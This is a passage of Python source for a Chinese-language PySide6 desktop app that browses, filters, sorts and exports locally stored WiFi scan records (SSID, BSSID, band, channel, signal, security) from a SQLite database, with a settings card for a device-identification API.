        card, cl = self._make_card("在线模型 (设备识别 API)")
        cfg = load_config()

        row = QHBoxLayout()
        row.addWidget(QLabel("API 地址:"))
        self.cfg_base = QLineEdit(cfg["base_url"])
        row.addWidget(self.cfg_base, 1)
        cl.addLayout(row)

        row = QHBoxLayout()
        row.addWidget(QLabel("API Key:"))
        self.cfg_key = QLineEdit(cfg["api_key"])
        self.cfg_key.setEchoMode(QLineEdit.Password)
        self.cfg_key.setPlaceholderText("sk-...")
        row.addWidget(self.cfg_key, 1)
        cl.addLayout(row)

        row = QHBoxLayout()
        row.addWidget(QLabel("模型:"))
        self.cfg_model = QLineEdit(cfg["model"])
        row.addWidget(self.cfg_model, 1)
        cl.addLayout(row)

        btn_save = QPushButton("保存配置")
        btn_save.setObjectName("primary")
        btn_save.clicked.connect(self._save_settings)
        cl.addWidget(btn_save)
        self.cfg_hint = QLabel("")
        self.cfg_hint.setObjectName("muted")
        cl.addWidget(self.cfg_hint)
        lay.addWidget(card)

        lay.addStretch(1)
        return page

    def _save_settings(self):
        cfg = {
            "base_url": self.cfg_base.text().strip() or DEFAULT_AI["base_url"],
            "api_key": self.cfg_key.text().strip(),
            "model": self.cfg_model.text().strip() or DEFAULT_AI["model"],
        }
        try:
            save_config(cfg)
            self.cfg_hint.setText("已保存")
            self.cfg_hint.setStyleSheet("color: #34d399;")
        except OSError as e:
            self.cfg_hint.setText(f"保存失败: {e}")
            self.cfg_hint.setStyleSheet("color: #f87171;")

    def _build_network_page(self):
        page = QWidget()
        outer = QVBoxLayout(page)
        outer.setContentsMargins(16, 14, 16, 14)
        outer.setSpacing(12)

        # 标题
        head = QHBoxLayout()
        title = QLabel("WiFi 分析台")
        title.setStyleSheet("font-size: 24px; font-weight: 700; color: #a5b4fc;")
        sub = QLabel("本地离线分析 · Qt 桌面软件")
        sub.setObjectName("muted")
        dbp = QLabel(f"数据库: {os.path.abspath(self.db_path)}")
        dbp.setObjectName("muted")
        head.addWidget(title)
        head.addSpacing(12)
        head.addWidget(sub)
        head.addStretch(1)
        head.addWidget(dbp)
        outer.addLayout(head)

        # 统计卡片
        self.card_stats, sl = self._make_card("统计概览")
        self.lbl_stats = QLabel("加载中…")
        self.lbl_stats.setObjectName("muted")
        self.lbl_stats.setWordWrap(True)
        sl.addWidget(self.lbl_stats)
        outer.addWidget(self.card_stats)

        # 搜索与过滤卡片
        self.card_search, fl = self._make_card("搜索与过滤")

        row1 = QHBoxLayout()
        row1.addWidget(QLabel("名称(SSID):"))
        self.var_q = QLineEdit()
        self.var_q.setPlaceholderText("按名称搜索…")
        self.var_q.setMinimumWidth(280)
        self.var_q.returnPressed.connect(self.refresh_all)
        row1.addWidget(self.var_q)
        self.var_exact = QCheckBox("精确匹配")
        self.var_exact.toggled.connect(self.refresh_networks)
        row1.addWidget(self.var_exact)
        btn_search = QPushButton("搜索")
        btn_search.setObjectName("primary")
        btn_search.clicked.connect(self.refresh_all)
        row1.addWidget(btn_search)
        btn_reset = QPushButton("重置")
        btn_reset.clicked.connect(self.reset_filters)
        row1.addWidget(btn_reset)
        row1.addStretch(1)
        fl.addLayout(row1)

        row2 = QHBoxLayout()
        row2.addWidget(QLabel("频段:"))
        self.var_band = QComboBox()
        self.var_band.addItems(["全部", "2.4 GHz", "5 GHz"])
        self.var_band.currentTextChanged.connect(lambda _: self.refresh_networks())
        row2.addWidget(self.var_band)

        row2.addWidget(QLabel("加密:"))
        self.var_sec = QComboBox()
        self.var_sec.addItems(["全部", "Open", "WPA PSK", "WPA2 PSK",
                               "WPA/WPA2 PSK", "WPA2/WPA3 PSK", "WPA3"])
        self.var_sec.currentTextChanged.connect(lambda _: self.refresh_networks())
        row2.addWidget(self.var_sec)

        row2.addWidget(QLabel("信道:"))
        self.var_ch = QLineEdit()
        self.var_ch.setFixedWidth(50)
        self.var_ch.returnPressed.connect(self.refresh_networks)
        row2.addWidget(self.var_ch)

        row2.addWidget(QLabel("最小信号:"))
        self.var_rssi = QLineEdit()
        self.var_rssi.setFixedWidth(60)
        self.var_rssi.returnPressed.connect(self.refresh_networks)
        row2.addWidget(self.var_rssi)

        self.var_present = QCheckBox("仅当前可见")
        self.var_present.toggled.connect(self.refresh_networks)
        row2.addWidget(self.var_present)
        row2.addStretch(1)
        fl.addLayout(row2)

        row3 = QHBoxLayout()
        btn_csv = QPushButton("导出 CSV")
        btn_csv.clicked.connect(lambda: self.export("csv"))
        btn_json = QPushButton("导出 JSON")
        btn_json.clicked.connect(lambda: self.export("json"))
        btn_dedup = QPushButton("去重检查")
        btn_dedup.setObjectName("danger")
        btn_dedup.clicked.connect(self.dedup)
        row3.addWidget(btn_csv)
        row3.addWidget(btn_json)
        row3.addWidget(btn_dedup)
        row3.addStretch(1)
        fl.addLayout(row3)
        outer.addWidget(self.card_search)

        # 表格卡片
        self.card_tbl = QFrame()
        self.card_tbl.setObjectName("card")
        tl = QVBoxLayout(self.card_tbl)
        tl.setContentsMargins(14, 10, 14, 12)
        tl.setSpacing(8)
        tbl_head = QHBoxLayout()
        ttl = QLabel("网络列表")
        ttl.setObjectName("cardTitle")
        tbl_head.addWidget(ttl)
        self.lbl_sort = QLabel("")
        self.lbl_sort.setObjectName("sortHint")
        tbl_head.addWidget(self.lbl_sort)
        tbl_head.addStretch(1)
        tl.addLayout(tbl_head)
        self.table = QTableWidget(0, len(TABLE_HEADERS))
        self.table.setHorizontalHeaderLabels(TABLE_HEADERS)
        self.table.setAlternatingRowColors(True)
        self.table.setSelectionBehavior(QAbstractItemView.SelectRows)
        self.table.setSelectionMode(QAbstractItemView.ExtendedSelection)
        self.table.setEditTriggers(QAbstractItemView.NoEditTriggers)
        self.table.verticalHeader().setVisible(False)
        self.table.setSortingEnabled(False)  # 手动排序（数值/文本感知）
        self.table.itemClicked.connect(self._dev_click_keep)
        self.table.itemDoubleClicked.connect(self._dev_double_unselect)
        self._sort_col = None
        self._sort_desc = False
        hdr = self.table.horizontalHeader()
        hdr.setSectionResizeMode(QHeaderView.Interactive)
        hdr.setSectionResizeMode(1, QHeaderView.Stretch)  # SSID 拉伸
        hdr.setSortIndicatorShown(True)
        hdr.setSectionsClickable(True)
        hdr.sectionClicked.connect(self._on_header_click)
        widths = {"present": 60, "ssid": 160, "bssid": 150, "band": 95, "channel": 55,
                  "rssi": 70, "security": 130, "phy": 90, "first_seen": 155,
                  "last_seen": 155, "seen_count": 60}
        for i, c in enumerate(TABLE_COLS):
            self.table.setColumnWidth(i, widths[c])
        tl.addWidget(self.table)
        outer.addWidget(self.card_tbl, 1)

        self.lbl_total = QLabel("")
        self.lbl_total.setObjectName("muted")
        outer.addWidget(self.lbl_total)
        return page

    # ---- 数据 ----
    def _filter_params(self):
        name = self.var_q.text().strip() or None
        band = self.var_band.currentText()
        sec = self.var_sec.currentText()
        ch = self.var_ch.text().strip()
        rssi = self.var_rssi.text().strip()
        return {
            "name": name,
            "exact": self.var_exact.isChecked(),
            "band": band if band and band != "全部" else None,
            "security": sec if sec and sec != "全部" else None,
            "channel": int(ch) if ch.isdigit() else None,
            "min_rssi": int(rssi) if rssi.lstrip("-").isdigit() else None,
            "present_only": self.var_present.isChecked(),
        }

    def refresh_all(self):
        self.refresh_stats()
        self.refresh_networks()

    def refresh_stats(self):
        try:
            conn = sqlite3.connect(self.db_path, timeout=10)
            total, present = conn.execute(
                "SELECT COUNT(*), SUM(is_present) FROM networks").fetchone()
            total = total or 0
            present = present or 0
            avg = conn.execute(
                "SELECT AVG(rssi) FROM networks WHERE is_present=1").fetchone()[0]
            hist = conn.execute("SELECT COUNT(*) FROM scan_history").fetchone()[0]
            bands = conn.execute(
                "SELECT band, COUNT(*) FROM networks GROUP BY band ORDER BY 2 DESC").fetchall()
            secs = conn.execute(
                "SELECT security, COUNT(*) FROM networks GROUP BY security ORDER BY 2 DESC").fetchall()
            conn.close()
            band_txt = " · ".join(f"{b or '(未知)'}: <span style='color:#34d399'>{c}</span>" for b, c in bands) or "—"
            sec_txt = " · ".join(f"{s or '(未知)'}: <span style='color:#34d399'>{c}</span>" for s, c in secs) or "—"
            avg_txt = f"{avg:.0f} dBm" if present else "—"
            self.lbl_stats.setText(
                f"累计发现 AP: <span style='color:#34d399'>{total}</span>    "
                f"当前可见: <span style='color:#34d399'>{present}</span>    "
                f"平均信号: <span style='color:#34d399'>{avg_txt}</span>    "
                f"历史快照轮数: <span style='color:#34d399'>{hist}</span>\n"
                f"按频段: {band_txt}\n按加密: {sec_txt}")
        except sqlite3.Error:
            self.lbl_stats.setText("数据库不可用")

    def refresh_networks(self):
        f = self._filter_params()
        try:
            conn = sqlite3.connect(self.db_path, timeout=10)
            sql = ("SELECT bssid, ssid, band, channel, second_channel, rssi, phy_mode, "
                   "security, is_hidden, first_seen, last_seen, seen_count, is_present "
                   "FROM networks WHERE 1=1")
            params = []
            if f["name"]:
                op = "=" if f["exact"] else "LIKE"
                val = f["name"] if f["exact"] else f"%{f['name']}%"
                sql += f" AND ssid {op} ? COLLATE NOCASE"
                params.append(val)
            if f["band"]:
                sql += " AND band = ?"
                params.append(f["band"])
            if f["security"]:
                sql += " AND security LIKE ?"
                params.append(f"%{f['security']}%")
            if f["channel"] is not None:
                sql += " AND channel = ?"
                params.append(f["channel"])
            if f["min_rssi"] is not None:
                sql += " AND rssi >= ?"
                params.append(f["min_rssi"])
            if f["present_only"]:
                sql += " AND is_present = 1"
            sql += " ORDER BY band, channel, rssi DESC LIMIT 2000"
            self._rows = conn.execute(sql, params).fetchall()
            conn.close()
        except sqlite3.Error as e:
            QMessageBox.critical(self, "错误", f"查询失败: {e}")
            return

        self._fill_table()

    def _row_key(self, row, col):
        """返回某列的排序键。数值列（状态/信道/信号/次数）按数值，其余按文本。"""
        idx = {0: 12, 1: 1, 2: 0, 3: 2, 4: 3, 5: 5, 6: 7, 7: 6,
               8: 9, 9: 10, 10: 11}[col]
        v = row[idx]
        if col in (0, 4, 5, 10):
            return (v if v is not None else -1e9,)
        return (str(v or "").lower(),)

    def _on_header_click(self, col):
        """点击表头排序：同列切换升/降序，新列默认升序。"""
        if self._sort_col == col:
            self._sort_desc = not self._sort_desc
        else:
            self._sort_col = col
            self._sort_desc = False
        self._fill_table()
        hdr = self.table.horizontalHeader()
        order = Qt.DescendingOrder if self._sort_desc else Qt.AscendingOrder
        hdr.setSortIndicator(col, order)
        name = TABLE_HEADERS[col]
        if self._sort_desc:
            self.lbl_sort.setText(f"按「{name}」从大到小 ▼")
        else:
            self.lbl_sort.setText(f"按「{name}」从小到大 ▲")

    def _fill_table(self):
        rows = self._rows
        if self._sort_col is not None:
            rows = sorted(rows, key=lambda r: self._row_key(r, self._sort_col),
                          reverse=self._sort_desc)
        self.table.setSortingEnabled(False)
        self.table.setRowCount(len(rows))
        for row, r in enumerate(rows):
            (bssid, ssid, band, channel, _sc, rssi, phy, security, _hid,
             first, last, seen, present) = r
            status = "●" if present else "○"
            cells = (status, ssid or "(隐藏网络)", bssid, band or "", str(channel or ""),
                     f"{rssi} dBm" if rssi is not None else "—", security or "",
                     phy or "", str(first or "")[:19], str(last or "")[:19], str(seen or ""))
            for col, val in enumerate(cells):
                item = QTableWidgetItem(val)
                if col == 0:
                    item.setForeground(QColor(GREEN if present else OFF))
                    item.setTextAlignment(Qt.AlignCenter)
                elif col == 1:
                    item.setFont(QFont("Microsoft YaHei UI", 10, QFont.Bold))
                self.table.setItem(row, col, item)
        self.lbl_total.setText(f"共 {len(rows)} 条记录")

    def reset_filters(self):
        self.var_q.clear()
        self.var_exact.setChecked(False)
        self.var_band.setCurrentIndex(0)
        self.var_sec.setCurrentIndex(0)
        self.var_ch.clear()
        self.var_rssi.clear()
        self.var_present.setChecked(False)
        self.refresh_all()

    def _export_rows(self):
        f = self._filter_params()
        conn = sqlite3.connect(self.db_path, timeout=10)
        sql = ("SELECT bssid, ssid, band, channel, second_channel, rssi, phy_mode, "
               "security, is_hidden, first_seen, last_seen, seen_count, is_present "
               "FROM networks WHERE 1=1")
        params = []
        if f["name"]:
            op = "=" if f["exact"] else "LIKE"
            val = f["name"] if f["exact"] else f"%{f['name']}%"
            sql += f" AND ssid {op} ? COLLATE NOCASE"
            params.append(val)
        if f["band"]:
            sql += " AND band = ?"
            params.append(f["band"])
        if f["security"]:
            sql += " AND security LIKE ?"
            params.append(f"%{f['security']}%")
        if f["channel"] is not None:
            sql += " AND channel = ?"
            params.append(f["channel"])
        if f["min_rssi"] is not None:
            sql += " AND rssi >= ?"
            params.append(f["min_rssi"])
        if f["present_only"]:
            sql += " AND is_present = 1"
        sql += " ORDER BY band, channel, rssi DESC"
        rows = conn.execute(sql, params).fetchall()
        conn.close()
        return rows

    def export(self, fmt):
        rows = self._export_rows()
        if not rows:
            QMessageBox.information(self, "导出", "没有可导出的记录")
            return
        cols = ("bssid", "ssid", "band", "channel", "second_channel", "rssi",
                "phy_mode", "security", "is_hidden", "first_seen", "last_seen",
                "seen_count", "is_present")
        path, _ = QFileDialog.getSaveFileName(
            self, "导出扫描数据", f"scan_networks.{fmt}",
            f"{fmt.upper()} 文件 (*.{fmt})")
        if not path:
            return
        try:
            if fmt == "csv":
                def esc(v):
                    s = str(v if v is not None else "")
                    return (f'"{s.replace(chr(34), chr(34) * 2)}"'
                            if any(c in s for c in ',"\n') else s)
                with open(path, "w", encoding="utf-8-sig", newline="") as f:
                    f.write(",".join(cols) + "\n")
                    for r in rows:
                        f.write(",".join(esc(v) for v in r) + "\n")
            else:
                data = [dict(zip(cols, r)) for r in rows]
                with open(path, "w", encoding="utf-8") as f:
                    json.dump(data, f, ensure_ascii=False, indent=2)
            QMessageBox.information(self, "导出", f"已导出 {len(rows)} 条记录 ->\n{path}")
        except OSError as e:
            QMessageBox.critical(self, "错误", f"导出失败: {e}")

    def dedup(self):
        try:
            conn = sqlite3.connect(self.db_path, timeout=10)
            dup = conn.execute(
                "SELECT COUNT(*) FROM (SELECT LOWER(bssid) b FROM networks "
                "GROUP BY b HAVING COUNT(DISTINCT bssid) > 1)").fetchone()[0]
            total = conn.execute("SELECT COUNT(*) FROM networks").fetchone()[0]
            conn.close()
            QMessageBox.information(
                self, "去重检查",
                f"主键(BSSID)约束已保证无完全重复。\n"
                f"大小写伪重复组数: {dup}\n"
                f"库内记录总数: {total}\n\n"
                f"如需清理失效记录，请在命令行使用:\n"
                f"python wifi_scan_db.py dedup --stale-days N --purge")
        except sqlite3.Error as e:
            QMessageBox.critical(self, "错误", f"去重失败: {e}")


def main():
    ap = argparse.ArgumentParser(description="WiFi 本地分析桌面软件（Qt/PySide6，不依赖浏览器）")
    ap.add_argument("--db", default=DEFAULT_DB, help=f"SQLite 数据库路径（默认 {DEFAULT_DB}）")
    args = ap.parse_args()

    db_path = ensure_db_path(args.db)
    if not os.path.exists(db_path):
        print(f"[!] 数据库不存在: {db_path}")
        print("    请先运行 wifi_scan_db.py collect 采集数据。")
        raise SystemExit(1)

    conn = sqlite3.connect(db_path, timeout=10)
    try:
        conn.execute("SELECT 1 FROM networks LIMIT 1")
    except sqlite3.Error:
        print(f"[!] 数据库缺少 networks 表，可能不是扫描数据库: {db_path}")
        raise SystemExit(1)
    finally:
        conn.close()

    app = QApplication(sys.argv)
    win = WifiAnalyzerWindow(db_path)
    win.show()
    sys.exit(app.exec())


if __name__ == "__main__":
    main()
